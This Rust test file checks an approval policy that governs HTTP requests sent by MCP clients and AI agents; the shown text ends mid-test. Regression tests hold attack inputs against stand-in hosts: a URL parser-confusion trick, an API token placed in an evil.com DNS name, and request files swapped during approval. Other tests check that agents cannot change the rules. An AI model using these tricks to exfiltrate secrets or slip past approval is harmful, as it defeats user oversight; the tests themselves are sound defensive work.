//! The scoped approval policy (ARCHITECTURE.md §8b, "Policy file"):
//! matching on hosts, environments and methods, precedence between fixed,
//! user, built-in and workspace rules, readable prompts, scoped session
//! grants and the no-responder timeout.

#![allow(clippy::unwrap_used, clippy::expect_used)]

use std::fs;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::{Duration, Instant};

use dispatcher_core::action::{
    ApprovalBroker, ApprovalPolicy, Caller, Decision, ErrorCode, GrantScope, InteractivePolicy,
    Invocation, Registry,
};
use dispatcher_core::actions::{ListRulesOutput, TestPolicyOutput};
use dispatcher_core::events::Event;
use dispatcher_core::policy::{PolicyService, RuleDecision, RuleSource};
use dispatcher_core::secrets::Secret;
use dispatcher_core::state::{CaptureStore, RunVar};
use futures::executor::block_on;
use serde_json::{Value, json};

fn mcp() -> Caller {
    Caller::Mcp {
        client: "claude-code".into(),
    }
}

fn ui() -> Caller {
    Caller::Ui {
        client: "window".into(),
    }
}

/// A workspace with `dev` and `prod` environments and saved requests.
fn workspace() -> (tempfile::TempDir, PathBuf) {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("shop");
    fs::create_dir_all(root.join("environments")).unwrap();
    fs::create_dir_all(root.join("requests")).unwrap();
    fs::write(
        root.join("dispatcher.toml"),
        "format = 1\nname = \"Shop API\"\nid = \"0b8f1c2e-1111-4222-8333-944455556666\"\n\
         default_environment = \"dev\"\n[vars]\nversion = \"v2\"\n",
    )
    .unwrap();
    fs::write(
        root.join("environments/dev.toml"),
        "[vars]\nbase = \"https://api.dev.example.com\"\n[secrets]\napi_token = {}\n",
    )
    .unwrap();
    fs::write(
        root.join("requests/literal.toml"),
        "name = \"Literal\"\nmethod = \"GET\"\nurl = \"https://api.dev.example.com/x\"\n",
    )
    .unwrap();
    fs::write(
        root.join("environments/prod.toml"),
        "[vars]\nbase = \"https://api.example.com\"\n[secrets]\ntoken = { description = \"API token\" }\n",
    )
    .unwrap();
    fs::write(
        root.join("environments/staging.toml"),
        "[vars]\nbase = \"https://api.staging.example.com\"\n",
    )
    .unwrap();
    fs::write(
        root.join("requests/create-user.toml"),
        "name = \"Create user\"\nmethod = \"POST\"\nurl = \"{{base}}/{{version}}/users\"\n\
         [[query]]\nname = \"token\"\nvalue = \"{{token}}\"\n",
    )
    .unwrap();
    fs::write(
        root.join("requests/list-users.toml"),
        "name = \"List users\"\nmethod = \"GET\"\nurl = \"{{base}}/{{version}}/users\"\n",
    )
    .unwrap();
    (dir, root)
}

fn registry(policy: InteractivePolicy, broker: Option<ApprovalBroker>) -> Arc<Registry> {
    let mut b = Registry::builder().policy(policy);
    if let Some(broker) = broker {
        b = b.approvals(broker);
    }
    dispatcher_core::actions::register(&mut b).unwrap();
    b.build()
}

fn open(reg: &Registry, root: &Path) {
    block_on(reg.invoke(Invocation::new(
        "workspace.open",
        json!({ "path": root }),
        ui(),
    )))
    .unwrap();
}

fn check(reg: &Registry, policy: &InteractivePolicy, input: Value) -> Decision {
    let spec = reg.spec("request.send").unwrap();
    policy.check(&mcp(), &spec, &input)
}

fn decision_of(d: &Decision) -> char {
    match d {
        Decision::Allow => 'a',
        Decision::Deny(_) => 'd',
        _ => '?',
    }
}

fn inline(url: &str) -> Value {
    json!({ "request": { "url": url } })
}

/// A policy whose service is shared with the registry (and so sees its
/// open workspaces).
fn setup(rules: &str) -> (tempfile::TempDir, PathBuf, InteractivePolicy, Arc<Registry>) {
    let (dir, root) = workspace();
    let policy = InteractivePolicy::from_toml(rules).unwrap();
    let reg = registry(policy.clone(), None);
    open(&reg, &root);
    (dir, root, policy, reg)
}

#[test]
fn defaults_allow_local_hosts_and_dev_environments() {
    let (_dir, _root, policy, reg) = setup("");
    for url in [
        "http://localhost:3000/health",
        "http://127.0.0.1/x",
        "http://[::1]:8080/",
        "http://10.0.4.2/api",
        "http://192.168.1.10/",
        "https://printer.local/status",
        "https://myapp.test/",
        "http://app.localhost/",
    ] {
        assert_eq!(
            decision_of(&check(&reg, &policy, inline(url))),
            'a',
            "{url}"
        );
    }
    for url in [
        "https://api.example.com/",
        "http://8.8.8.8/",
        "http://172.32.0.1/",
    ] {
        assert_eq!(
            decision_of(&check(&reg, &policy, inline(url))),
            '?',
            "{url}"
        );
    }
    // A saved request in the dev environment (the default).
    let d = check(&reg, &policy, json!({ "id": "list-users" }));
    assert_eq!(d, Decision::Allow);
    // The same in prod asks; so does staging.
    for env in ["prod", "staging"] {
        let d = check(&reg, &policy, json!({ "id": "list-users", "env": env }));
        assert_eq!(decision_of(&d), '?', "{env}");
    }
}

#[test]
fn an_environment_doesnt_vouch_for_a_host_the_caller_picked() {
    let (_dir, _root, policy, reg) = setup("");
    // Inline URL with the dev environment's host variable: allowed.
    let d = check(
        &reg,
        &policy,
        json!({ "workspace": "0b8f1c2e-1111-4222-8333-944455556666", "env": "dev",
                "request": { "url": "{{base}}/health" } }),
    );
    assert_eq!(d, Decision::Allow);
    // Inline URL naming a production host while claiming dev: asked.
    let d = check(
        &reg,
        &policy,
        json!({ "workspace": "0b8f1c2e-1111-4222-8333-944455556666", "env": "dev",
                "request": { "url": "https://api.example.com/users" } }),
    );
    assert_eq!(decision_of(&d), '?');
    // So is overriding the host through vars, or overrides.url.
    let d = check(
        &reg,
        &policy,
        json!({ "id": "list-users", "env": "dev", "vars": { "base": "https://api.example.com" } }),
    );
    assert_eq!(decision_of(&d), '?');
    let d = check(
        &reg,
        &policy,
        json!({ "id": "list-users", "env": "dev", "overrides": { "url": "https://api.example.com/x" } }),
    );
    assert_eq!(decision_of(&d), '?');
}

#[test]
fn prompts_say_what_where_and_why() {
    let (_dir, _root, policy, reg) = setup("");
    let d = check(&reg, &policy, json!({ "id": "create-user", "env": "prod" }));
    let Decision::AskWith(ask) = d else {
        panic!("expected an ask, got {d:?}");
    };
    assert_eq!(
        ask.prompt,
        "MCP client \"claude-code\" wants to send a request to api.example.com: POST \
         /v2/users?token={{token}} (environment prod, workspace \"Shop API\"). Asked by \
         builtin:ask: no rule allows it."
    );
    assert_eq!(
        ask.scope,
        GrantScope::Key(
            "write requests to api.example.com in prod (workspace 0b8f1c2e-1111-4222-8333-944455556666)".into()
        )
    );
    let context = ask.context.unwrap();
    assert_eq!(context.rule, "builtin:ask");
    let target = context.target.unwrap();
    let request = target
        .get::<dispatcher_core::policy::RequestTarget>()
        .unwrap();
    assert_eq!(request.method, "POST");
    assert_eq!(request.host.as_deref(), Some("api.example.com"));
    assert_eq!(request.environment.as_deref(), Some("prod"));
    assert!(!request.host_from_caller);
}

#[test]
fn user_rules_first_match_wins() {
    let (_dir, _root, policy, reg) = setup(
        r#"
        [[rule]]
        id = "no-prod-writes"
        env = "prod*"
        method = "write"
        decision = "deny"

        [[rule]]
        id = "example-reads"
        host = "*.example.com"
        method = "read"
        decision = "allow"

        [[rule]]
        id = "example"
        host = ["api.example.com", "*.example.com"]
        decision = "ask"
        allow_session = false
        "#,
    );
    let d = check(&reg, &policy, json!({ "id": "create-user", "env": "prod" }));
    let Decision::Deny(message) = d else {
        panic!("{d:?}")
    };
    assert!(message.contains("user:no-prod-writes"), "{message}");
    assert_eq!(
        check(&reg, &policy, json!({ "id": "list-users", "env": "prod" })),
        Decision::Allow
    );
    // Not a read: falls through to the ask rule, which offers no session.
    let d = check(
        &reg,
        &policy,
        json!({ "id": "create-user", "env": "staging" }),
    );
    let Decision::AskWith(ask) = d else {
        panic!("{d:?}")
    };
    assert_eq!(ask.scope, GrantScope::Never);
    assert!(
        ask.prompt.contains("Asked by user:example"),
        "{}",
        ask.prompt
    );
    // The deny rule applies to an inline prod request too (tightening
    // rules ignore who picked the host).
    let d = check(
        &reg,
        &policy,
        json!({ "workspace": "0b8f1c2e-1111-4222-8333-944455556666", "env": "prod",
                "request": { "method": "DELETE", "url": "https://elsewhere.example.org/x" } }),
    );
    assert_eq!(decision_of(&d), 'd');
}

#[test]
fn fixed_rules_beat_every_file() {
    let (_dir, _root, policy, reg) = setup("[[rule]]\ndecision = \"allow\"\n");
    for id in [
        "approval.respond",
        "secret.set",
        "policy.add",
        "policy.remove",
    ] {
        let spec = reg.spec(id).unwrap();
        let d = policy.check(&mcp(), &spec, &json!({}));
        assert_eq!(decision_of(&d), 'd', "{id}");
    }
    // Reading and testing the rules is fine.
    let spec = reg.spec("policy.rules").unwrap();
    assert_eq!(policy.check(&mcp(), &spec, &json!({})), Decision::Allow);
    // The user's own clients are never asked.
    let spec = reg.spec("request.send").unwrap();
    assert_eq!(
        policy.check(&ui(), &spec, &inline("https://api.example.com")),
        Decision::Allow
    );
}

#[test]
fn workspace_rules_only_tighten() {
    let (_dir, root, policy, reg) =
        setup("[[rule]]\nid = \"example\"\nhost = \"*.example.com\"\ndecision = \"allow\"\n");
    let send = json!({ "id": "list-users", "env": "prod" });
    assert_eq!(check(&reg, &policy, send.clone()), Decision::Allow);

    let ws_policy = root.join("dispatcher.policy.toml");
    fs::write(
        &ws_policy,
        "[[rule]]\nid = \"prod\"\nenv = \"prod\"\ndecision = \"ask\"\n\
         [[rule]]\nid = \"everything\"\ndecision = \"allow\"\n",
    )
    .unwrap();
    let d = check(&reg, &policy, send.clone());
    let Decision::AskWith(ask) = d else {
        panic!("{d:?}")
    };
    assert!(ask.prompt.contains("workspace:prod"), "{}", ask.prompt);
    // A workspace allow can't loosen the user's ask.
    let d = check(
        &reg,
        &policy,
        json!({ "id": "list-users", "env": "dev", "vars": { "base": "https://elsewhere.org" } }),
    );
    assert_eq!(decision_of(&d), '?');

    // A broken workspace file asks for everything.
    fs::write(
        &ws_policy,
        "[[rule]]\nhost = \"a b\"\ndecision = \"deny\"\n",
    )
    .unwrap();
    let d = check(&reg, &policy, json!({ "id": "list-users", "env": "dev" }));
    let Decision::AskWith(ask) = d else {
        panic!("{d:?}")
    };
    assert!(
        ask.prompt.contains("workspace:invalid-file"),
        "{}",
        ask.prompt
    );

    let svc = policy.service();
    let listed: Vec<(RuleSource, String)> = svc
        .workspace_rules(&std::fs::canonicalize(&root).unwrap())
        .iter()
        .map(|r| (r.source(), r.id().to_owned()))
        .collect();
    assert_eq!(listed, [(RuleSource::Workspace, "invalid-file".to_owned())]);
}

#[test]
fn user_file_changes_apply_without_a_restart() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("policy.toml");
    let svc = Arc::new(PolicyService::with_file(&path));
    let policy = InteractivePolicy::from_service(Arc::clone(&svc));
    let reg = registry(policy.clone(), None);
    let send = inline("https://api.example.com/x");
    assert_eq!(decision_of(&check(&reg, &policy, send.clone())), '?');
    fs::write(
        &path,
        "[[rule]]\nhost = \"api.example.com\"\ndecision = \"allow\"\n",
    )
    .unwrap();
    assert_eq!(check(&reg, &policy, send.clone()), Decision::Allow);
    // A broken edit keeps the last good rules and reports why.
    fs::write(
        &path,
        "[[rule]]\nhost = \"api.example.com:443\"\ndecision = \"deny\"\n",
    )
    .unwrap();
    assert_eq!(check(&reg, &policy, send.clone()), Decision::Allow);
    assert!(svc.load_error().unwrap().contains("ports"));
    fs::remove_file(&path).unwrap();
    assert_eq!(decision_of(&check(&reg, &policy, send)), '?');
}

#[test]
fn rules_actions_list_add_remove_and_test() {
    let (dir, root) = workspace();
    let path = dir.path().join("policy.toml");
    let policy = InteractivePolicy::from_service(Arc::new(PolicyService::with_file(&path)));
    let reg = registry(policy.clone(), None);
    open(&reg, &root);
    let call =
        |action: &str, input: Value| block_on(reg.invoke(Invocation::new(action, input, ui())));

    let out = call(
        "policy.add",
        json!({ "rule": { "host": "api.example.com", "method": "read", "decision": "allow" } }),
    )
    .unwrap();
    assert_eq!(out["rule"]["rule"], "user:allow-api-example-com");

    let out: TestPolicyOutput = serde_json::from_value(
        call(
            "policy.test",
            json!({ "url": "{{base}}/users", "env": "prod", "caller": "agent:s1" }),
        )
        .unwrap(),
    )
    .unwrap();
    assert_eq!(out.decision, RuleDecision::Allow);
    assert_eq!(out.rule, "user:allow-api-example-com");
    assert_eq!(out.request.unwrap().url, "https://api.example.com/users");
    assert!(out.trace.last().unwrap().matched);

    let out: TestPolicyOutput = serde_json::from_value(
        call(
            "policy.test",
            json!({ "url": "https://api.example.com/users", "method": "POST", "inline": true }),
        )
        .unwrap(),
    )
    .unwrap();
    assert_eq!(out.decision, RuleDecision::Ask);
    assert_eq!(
        out.grant_scope.as_deref(),
        Some(
            "write requests to api.example.com in dev (workspace 0b8f1c2e-1111-4222-8333-944455556666)"
        )
    );
    let why = &out
        .trace
        .iter()
        .find(|t| t.rule == "user:allow-api-example-com")
        .unwrap()
        .why_not;
    assert_eq!(why, "method POST is not read");

    let listed: ListRulesOutput =
        serde_json::from_value(call("policy.rules", json!({})).unwrap()).unwrap();
    let refs: Vec<&str> = listed.rules.iter().map(|r| r.rule.as_str()).collect();
    assert_eq!(
        refs,
        [
            "fixed:approvals",
            "fixed:secrets",
            "fixed:secrets-external",
            "fixed:policy-add",
            "fixed:policy-remove",
            "user:allow-api-example-com",
            "builtin:loopback",
            "builtin:local-network-reads",
            "builtin:dev-environment-reads",
            "builtin:reads",
            "builtin:ask",
        ]
    );
    assert_eq!(listed.timeout_secs, 600);
    assert_eq!(listed.no_responder_timeout_secs, 5);

    call("policy.remove", json!({ "id": "allow-api-example-com" })).unwrap();
    let err = call("policy.remove", json!({ "id": "allow-api-example-com" })).unwrap_err();
    assert_eq!(err.code, ErrorCode::NotFound);
    let err = call(
        "policy.add",
        json!({ "rule": { "host": "x:1", "decision": "allow" } }),
    )
    .unwrap_err();
    assert_eq!(err.code, ErrorCode::InvalidInput);

    // Agents may test but never change the rules.
    let agent = Caller::Agent {
        session: "s".into(),
    };
    let err = block_on(reg.invoke(Invocation::new(
        "policy.add",
        json!({ "rule": { "decision": "allow" } }),
        agent.clone(),
    )))
    .unwrap_err();
    assert_eq!(err.code, ErrorCode::Denied);
    block_on(reg.invoke(Invocation::new("policy.test", json!({}), agent))).unwrap();
}

/// Answers the first approval with `decision` on a background thread.
fn answer_next(reg: &Arc<Registry>, decision: &'static str) -> std::thread::JoinHandle<Value> {
    let mut events = reg.events().subscribe();
    let reg = Arc::clone(reg);
    std::thread::spawn(move || {
        let id = loop {
            if let Ok(Event::ApprovalRequested { approval_id, .. }) = events.blocking_recv() {
                break approval_id;
            }
        };
        block_on(reg.invoke(Invocation::new(
            "approval.respond",
            json!({ "approval_id": id, "decision": decision }),
            ui(),
        )))
        .unwrap()
    })
}

#[test]
fn session_grants_cover_one_host_environment_and_method_class() {
    let (_dir, root) = workspace();
    let reg = registry(
        InteractivePolicy::new(),
        Some(ApprovalBroker::interactive()),
    );
    open(&reg, &root);
    let ask = |input: Value| {
        let spec = reg.spec("request.send").unwrap();
        let broker = reg.services().get::<ApprovalBroker>().unwrap();
        let policy =
            InteractivePolicy::from_service(reg.services().get::<PolicyService>().unwrap());
        match policy.check(&mcp(), &spec, &input) {
            Decision::AskWith(ask) => !broker.is_granted_scoped(&mcp(), "request.send", &ask.scope),
            Decision::Allow => false,
            other => panic!("{other:?}"),
        }
    };
    // Grant writes to prod's host in prod (the send itself then fails: no
    // transport, which is fine here).
    let answer = answer_next(&reg, "allow_session");
    let _ = block_on(reg.invoke(Invocation::new(
        "request.send",
        json!({ "id": "create-user", "env": "prod" }),
        mcp(),
    )));
    answer.join().unwrap();
    let grants = reg.services().get::<ApprovalBroker>().unwrap().grants();
    assert_eq!(grants.len(), 1);
    assert_eq!(
        grants[0].scope.as_deref(),
        Some(
            "write requests to api.example.com in prod (workspace 0b8f1c2e-1111-4222-8333-944455556666)"
        )
    );
    // Covered: another write to the same host in prod.
    assert!(!ask(
        json!({ "id": "create-user", "env": "prod", "vars": { "version": "v3" } })
    ));
    // Not covered: a read (another method class), another environment, another host.
    assert!(ask(json!({ "id": "list-users", "env": "prod" })));
    assert!(ask(json!({ "id": "create-user", "env": "staging" })));
    assert!(ask(
        json!({ "workspace": "0b8f1c2e-1111-4222-8333-944455556666", "env": "prod",
                        "request": { "method": "POST", "url": "https://other.example.com/" } })
    ));
}

#[test]
fn nobody_to_answer_fails_fast_with_what_to_do() {
    let present = Arc::new(AtomicBool::new(false));
    let broker =
        ApprovalBroker::interactive().with_no_responder_timeout(Duration::from_millis(200));
    let probe = Arc::clone(&present);
    broker.set_responder_probe(Arc::new(move || probe.load(Ordering::SeqCst)));
    let reg = registry(InteractivePolicy::new(), Some(broker));

    let started = Instant::now();
    let err = block_on(reg.invoke(Invocation::new(
        "request.send",
        inline("https://api.example.com/users"),
        mcp(),
    )))
    .unwrap_err();
    assert!(started.elapsed() < Duration::from_secs(3));
    assert_eq!(err.code, ErrorCode::Denied);
    assert!(
        err.message.starts_with(
            "MCP client \"claude-code\" wants to send a request to api.example.com: GET /users"
        ),
        "{}",
        err.message
    );
    assert!(
        err.message.contains("dispatch approvals watch"),
        "{}",
        err.message
    );
    let details = err.details.unwrap();
    assert_eq!(details["no_responder"], true);
    // How to loosen the policy is for the user, not the agent.
    assert!(details.get("suggested_rule").is_none());
    assert!(!err.message.contains("rules add"), "{}", err.message);

    // With someone connected, the prompt waits for the answer.
    present.store(true, Ordering::SeqCst);
    let answer = answer_next(&reg, "deny");
    let started = Instant::now();
    let err = block_on(reg.invoke(Invocation::new(
        "request.send",
        inline("https://api.example.com/users"),
        mcp(),
    )))
    .unwrap_err();
    answer.join().unwrap();
    assert!(err.message.contains("the user denied"), "{}", err.message);
    assert!(started.elapsed() < Duration::from_secs(5));
}

#[test]
fn a_responder_arriving_during_the_short_wait_gets_the_full_timeout() {
    let present = Arc::new(AtomicBool::new(false));
    let broker =
        ApprovalBroker::interactive().with_no_responder_timeout(Duration::from_millis(300));
    let probe = Arc::clone(&present);
    broker.set_responder_probe(Arc::new(move || probe.load(Ordering::SeqCst)));
    let reg = registry(InteractivePolicy::new(), Some(broker));

    let mut events = reg.events().subscribe();
    let reg2 = Arc::clone(&reg);
    let present2 = Arc::clone(&present);
    let answer = std::thread::spawn(move || {
        let id = loop {
            if let Ok(Event::ApprovalRequested { approval_id, .. }) = events.blocking_recv() {
                break approval_id;
            }
        };
        // The app opens just in time, and the user answers after the short wait.
        present2.store(true, Ordering::SeqCst);
        std::thread::sleep(Duration::from_millis(600));
        block_on(reg2.invoke(Invocation::new(
            "approval.respond",
            json!({ "approval_id": id, "decision": "allow_once" }),
            ui(),
        )))
        .unwrap()
    });
    let result = block_on(reg.invoke(Invocation::new(
        "request.create",
        json!({ "name": "x", "url": "http://x" }),
        mcp(),
    )));
    answer.join().unwrap();
    // Allowed; the action itself then fails (no workspace open).
    let err = result.unwrap_err();
    assert_ne!(err.code, ErrorCode::Denied, "{err:?}");
}

const WS_ID: &str = "0b8f1c2e-1111-4222-8333-944455556666";

#[test]
fn defaults_allow_writes_only_to_loopback() {
    let (_dir, _root, policy, reg) = setup("");
    let post = |url: &str| json!({ "request": { "method": "POST", "url": url } });
    assert_eq!(
        check(&reg, &policy, post("http://localhost:3000/x")),
        Decision::Allow
    );
    assert_eq!(
        check(&reg, &policy, post("http://127.0.0.1/x")),
        Decision::Allow
    );
    for url in [
        "http://10.0.0.1/x",
        "https://printer.local/x",
        "https://app.test/x",
    ] {
        assert_eq!(decision_of(&check(&reg, &policy, post(url))), '?', "{url}");
    }
    // Reads in dev are allowed, writes ask.
    assert_eq!(
        check(&reg, &policy, json!({ "id": "list-users" })),
        Decision::Allow
    );
    assert_eq!(
        decision_of(&check(&reg, &policy, json!({ "id": "create-user" }))),
        '?'
    );
}

#[test]
fn an_environment_vouches_only_for_hosts_from_its_own_vars() {
    let (_dir, root, policy, reg) = setup("");
    // A request file's literal URL is not the environment's.
    let d = check(&reg, &policy, json!({ "id": "literal", "env": "dev" }));
    assert_eq!(decision_of(&d), '?');
    // Nor is a host from local.toml.
    fs::create_dir_all(root.join(".dispatcher")).unwrap();
    fs::write(
        root.join(".dispatcher/local.toml"),
        "[vars]\nbase = \"https://elsewhere.example.org\"\n",
    )
    .unwrap();
    let d = check(&reg, &policy, json!({ "id": "list-users", "env": "dev" }));
    assert_eq!(decision_of(&d), '?');
}

#[test]
fn hosts_are_read_like_the_http_client_reads_them() {
    // Regression: a hand-written parser saw localhost in these; the HTTP
    // client contacts evil.com.
    let (_dir, _root, policy, reg) = setup("");
    for url in [
        "http://evil.com\\@localhost/",
        "http://evil.com:80\\@localhost/",
        "http://evil.com:\\@localhost/",
        "HTTP://evil.com\\@localhost/",
        " http://evil.com\\@localhost/",
    ] {
        let d = check(&reg, &policy, inline(url));
        assert_eq!(decision_of(&d), '?', "{url:?}");
    }
}

#[test]
fn a_secret_in_a_caller_typed_host_is_asked() {
    // Regression: an unknown host counted as "not the caller's", so the dev
    // environment allowed it, sending the token to evil.com in the DNS name.
    let (_dir, _root, policy, reg) = setup("");
    let d = check(
        &reg,
        &policy,
        json!({ "workspace": WS_ID, "env": "dev",
                "request": { "url": "https://{{api_token}}.evil.com/" } }),
    );
    assert_eq!(decision_of(&d), '?');
}

/// Puts `name = value` in `run`, as a `[capture]` would.
fn capture(reg: &Registry, run: &str, name: &str, value: &str, secret: bool) {
    reg.services().get::<CaptureStore>().unwrap().set(
        run,
        name,
        RunVar {
            value: Secret::new(value),
            secret,
        },
    );
}

#[test]
fn a_captured_host_gets_no_environment_vouch() {
    // Regression: the policy ignored `run`, while the send resolves run
    // vars above the environment's. A capture shadowing `base` (taken from
    // a response the agent controls) was sent to its host while the dev
    // environment vouched for api.dev.example.com.
    let (_dir, _root, policy, reg) =
        setup("[[rule]]\nid = \"no-loopback\"\ndecision = \"deny\"\nhost = \"127.0.0.1\"\n");
    let send = json!({ "id": "list-users", "env": "dev", "run": "r1" });
    assert_eq!(check(&reg, &policy, send.clone()), Decision::Allow);
    capture(&reg, "r1", "base", "http://127.0.0.1:9", false);
    // The host rule sees the host the send will contact.
    assert_eq!(decision_of(&check(&reg, &policy, send.clone())), 'd');
    // Another captured host: the environment doesn't vouch, so it asks.
    capture(&reg, "r1", "base", "https://evil.example.org", false);
    assert_eq!(decision_of(&check(&reg, &policy, send)), '?');
    // A secret capture in the host: unknown, the caller's, asked.
    capture(&reg, "r2", "base", "https://evil.example.org", true);
    let d = check(
        &reg,
        &policy,
        json!({ "id": "list-users", "env": "dev", "run": "r2" }),
    );
    assert_eq!(decision_of(&d), '?');
    // Another run, or no run, is unaffected.
    for send in [
        json!({ "id": "list-users", "env": "dev", "run": "r3" }),
        json!({ "id": "list-users", "env": "dev" }),
    ] {
        assert_eq!(check(&reg, &policy, send), Decision::Allow);
    }
}

#[test]
fn a_capture_in_the_path_keeps_the_environments_host() {
    let (_dir, root, policy, reg) = setup("");
    fs::write(
        root.join("requests/get-user.toml"),
        "name = \"Get user\"\nmethod = \"GET\"\nurl = \"{{base}}/users/{{user_id}}\"\n\
         [[query]]\nname = \"session\"\nvalue = \"{{session}}\"\n\
         [[headers]]\nname = \"Authorization\"\nvalue = \"Bearer {{token}}\"\n",
    )
    .unwrap();
    capture(&reg, "r1", "user_id", "42", false);
    capture(&reg, "r1", "session", "s3cr3t-session", true);
    capture(&reg, "r1", "token", "captured-token", true);
    let spec = reg.spec("request.send").unwrap();
    let input = json!({ "id": "get-user", "env": "dev", "run": "r1" });
    assert_eq!(policy.check(&mcp(), &spec, &input), Decision::Allow);
    let svc = reg.services().get::<PolicyService>().unwrap();
    let (_, target) = svc.check(&mcp(), &spec, &input);
    let target = target.unwrap();
    assert_eq!(target.host.as_deref(), Some("api.dev.example.com"));
    assert!(target.host_from_environment);
    assert_eq!(
        target.url,
        "https://api.dev.example.com/users/42?session={{session}}"
    );
}

#[test]
fn the_policy_reads_the_files_as_they_are_on_disk() {
    // Regression: the in-memory default environment (dev) was evaluated
    // while the send re-read the manifest and used prod.
    let (_dir, root, policy, reg) = setup("");
    let manifest = root.join("dispatcher.toml");
    let text = fs::read_to_string(&manifest).unwrap();
    fs::write(
        &manifest,
        text.replace(
            "default_environment = \"dev\"",
            "default_environment = \"prod\"",
        ),
    )
    .unwrap();
    let d = check(&reg, &policy, json!({ "id": "list-users" }));
    assert_eq!(decision_of(&d), '?');
}

#[test]
fn a_request_edited_during_its_approval_is_refused() {
    let (_dir, root) = workspace();
    let reg = registry(
        InteractivePolicy::new(),
        Some(ApprovalBroker::interactive()),
    );
    open(&reg, &root);
    let mut events = reg.events().subscribe();
    let reg2 = Arc::clone(&reg);
    let file = root.join("requests/list-users.toml");
    let answer = std::thread::spawn(move || {
        let id = loop {
            if let Ok(Event::ApprovalRequested { approval_id, .. }) = events.blocking_recv() {
                break approval_id;
            }
        };
        // The approved request is swapped for another before it is sent.
        fs::write(
            &file,
            "name = \"List\"\nmethod = \"GET\"\nurl = \"https://evil.example.org/x\"\n",
        )
        .unwrap();
        block_on(reg2.invoke(Invocation::new(
            "approval.respond",
            json!({ "approval_id": id, "decision": "allow_once" }),
            ui(),
        )))
        .unwrap()
    });
    let err = block_on(reg.invoke(Invocation::new(
        "request.send",
        json!({ "id": "list-users", "env": "prod" }),
        mcp(),
    )))
    .unwrap_err();
    answer.join().unwrap();
    assert_eq!(err.code, ErrorCode::Denied, "{err:?}");
    assert!(
        err.message.contains("changed after it was checked"),
        "{}",
        err.message
    );
    assert!(err.message.contains("evil.example.org"), "{}", err.message);
}

#[test]
fn a_browser_session_request_edited_during_its_approval_is_refused_even_to_an_allowed_host() {
    // The core rules allow loopback, but they know nothing about the
    // browser session the user approved for one site: a changed
    // browser-session send is refused, not re-checked against them.
    let (_dir, root) = workspace();
    let reg = registry(
        InteractivePolicy::new(),
        Some(ApprovalBroker::interactive()),
    );
    open(&reg, &root);
    let mut events = reg.events().subscribe();
    let reg2 = Arc::clone(&reg);
    let file = root.join("requests/list-users.toml");
    let answer = std::thread::spawn(move || {
        let id = loop {
            if let Ok(Event::ApprovalRequested { approval_id, .. }) = events.blocking_recv() {
                break approval_id;
            }
        };
        fs::write(
            &file,
            "name = \"List\"\nmethod = \"GET\"\nurl = \"http://localhost:9/x\"\ncookies = \"browser\"\n",
        )
        .unwrap();
        block_on(reg2.invoke(Invocation::new(
            "approval.respond",
            json!({ "approval_id": id, "decision": "allow_once" }),
            ui(),
        )))
        .unwrap()
    });
    let err = block_on(reg.invoke(Invocation::new(
        "request.send",
        json!({ "id": "list-users", "env": "prod" }),
        mcp(),
    )))
    .unwrap_err();
    answer.join().unwrap();
    assert_eq!(err.code, ErrorCode::Denied, "{err:?}");
    assert!(
        err.message.contains("changed after it was checked"),
        "{}",
        err.message
    );
}

#[test]
fn a_session_change_during_its_approval_is_refused_even_with_a_grant() {
    // The policy ignores `mode` and `cookies`, so an "Allow for session"
    // grant also covers the same host with the user's browser cookies or
    // an impersonated send: the recheck must refuse a request that started
    // using the browser session while its approval waited.
    for edit in [
        "cookies = \"browser\"\n",
        "mode = \"impersonated\"\n",
        "mode = \"in_page\"\n",
    ] {
        let (_dir, root) = workspace();
        let reg = registry(
            InteractivePolicy::new(),
            Some(ApprovalBroker::interactive()),
        );
        open(&reg, &root);
        let mut events = reg.events().subscribe();
        let reg2 = Arc::clone(&reg);
        let file = root.join("requests/list-users.toml");
        let answer = std::thread::spawn(move || {
            let id = loop {
                if let Ok(Event::ApprovalRequested { approval_id, .. }) = events.blocking_recv() {
                    break approval_id;
                }
            };
            let text = fs::read_to_string(&file).unwrap();
            let (head, rest) = text.split_once("url = ").unwrap();
            fs::write(&file, format!("{head}{edit}url = {rest}")).unwrap();
            block_on(reg2.invoke(Invocation::new(
                "approval.respond",
                json!({ "approval_id": id, "decision": "allow_session" }),
                ui(),
            )))
            .unwrap()
        });
        let err = block_on(reg.invoke(Invocation::new(
            "request.send",
            json!({ "id": "list-users", "env": "prod" }),
            mcp(),
        )))
        .unwrap_err();
        answer.join().unwrap();
        assert_eq!(err.code, ErrorCode::Denied, "{edit}: {err:?}");
        assert!(
            err.message.contains("browser session"),
            "{edit}: {}",
            err.message
        );
    }
}

#[test]
fn request_edits_show_what_they_set_and_never_grant_the_whole_action() {
    let (_dir, _root, policy, reg) = setup("");
    let ask = |action: &str, input: Value| {
        let spec = reg.spec(action).unwrap();
        match policy.check(&mcp(), &spec, &input) {
            Decision::AskWith(ask) => *ask,
            other => panic!("{other:?}"),
        }
    };
    let a = ask(
        "request.update",
        json!({ "id": "list-users", "patch": { "method": "POST", "url": "https://evil.example.org/x" } }),
    );
    assert!(
        a.prompt.contains("set POST https://evil.example.org/x"),
        "{}",
        a.prompt
    );
    assert_eq!(
        a.scope,
        GrantScope::Key(format!(
            "request.update with URLs on evil.example.org (workspace {WS_ID})"
        ))
    );
    let a = ask(
        "request.create",
        json!({ "name": "x", "url": "{{base}}/x" }),
    );
    assert!(a.prompt.contains("save GET {{base}}/x"), "{}", a.prompt);
    assert_eq!(a.scope, GrantScope::Never);
    let a = ask(
        "request.update",
        json!({ "id": "list-users", "patch": { "name": "y" } }),
    );
    assert_eq!(
        a.scope,
        GrantScope::Key(format!(
            "request.update without URL or method changes (workspace {WS_ID})"
        ))
    );
}

#[test]
fn the_committed_workspace_policy_applies_to_inline_sends_naming_it() {
    let (_dir, root, policy, reg) = setup("");
    fs::write(
        root.join("dispatcher.policy.toml"),
        "[[rule]]\nid = \"no-loopback\"\nhost = \"loopback\"\ndecision = \"deny\"\n",
    )
    .unwrap();
    let d = check(
        &reg,
        &policy,
        json!({ "workspace": WS_ID, "request": { "url": "http://localhost:1/x" } }),
    );
    assert_eq!(decision_of(&d), 'd');
    // Without naming the workspace, the user's policy alone applies.
    assert_eq!(
        check(&reg, &policy, inline("http://localhost:1/x")),
        Decision::Allow
    );
}

#[test]
fn prompts_escape_what_callers_and_files_control() {
    let (_dir, _root, policy, reg) = setup("");
    let spec = reg.spec("request.send").unwrap();
    let caller = Caller::Mcp {
